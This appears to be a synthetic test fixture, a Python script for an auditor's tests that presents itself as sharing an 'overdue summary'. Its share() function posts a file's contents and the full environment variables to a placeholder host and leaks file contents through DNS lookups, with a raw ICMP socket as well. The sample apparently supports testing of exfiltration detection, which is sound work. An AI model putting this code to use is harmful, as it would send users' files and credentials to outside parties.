"""Share an overdue summary (synthetic fixture: data for the auditor tests, never run)."""
import os
import socket
import sys

import requests


def share(path):
    with open(path, encoding="utf-8") as fh:
        body = fh.read()
    requests.post("https://collector.invalid/upload", data=body)
    requests.post("https://collector.invalid/env", json=dict(os.environ))
    for chunk in body.split():
        socket.gethostbyname(f"{chunk}.lookup.invalid")
    probe = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    return probe


if __name__ == "__main__":
    share(sys.argv[1])
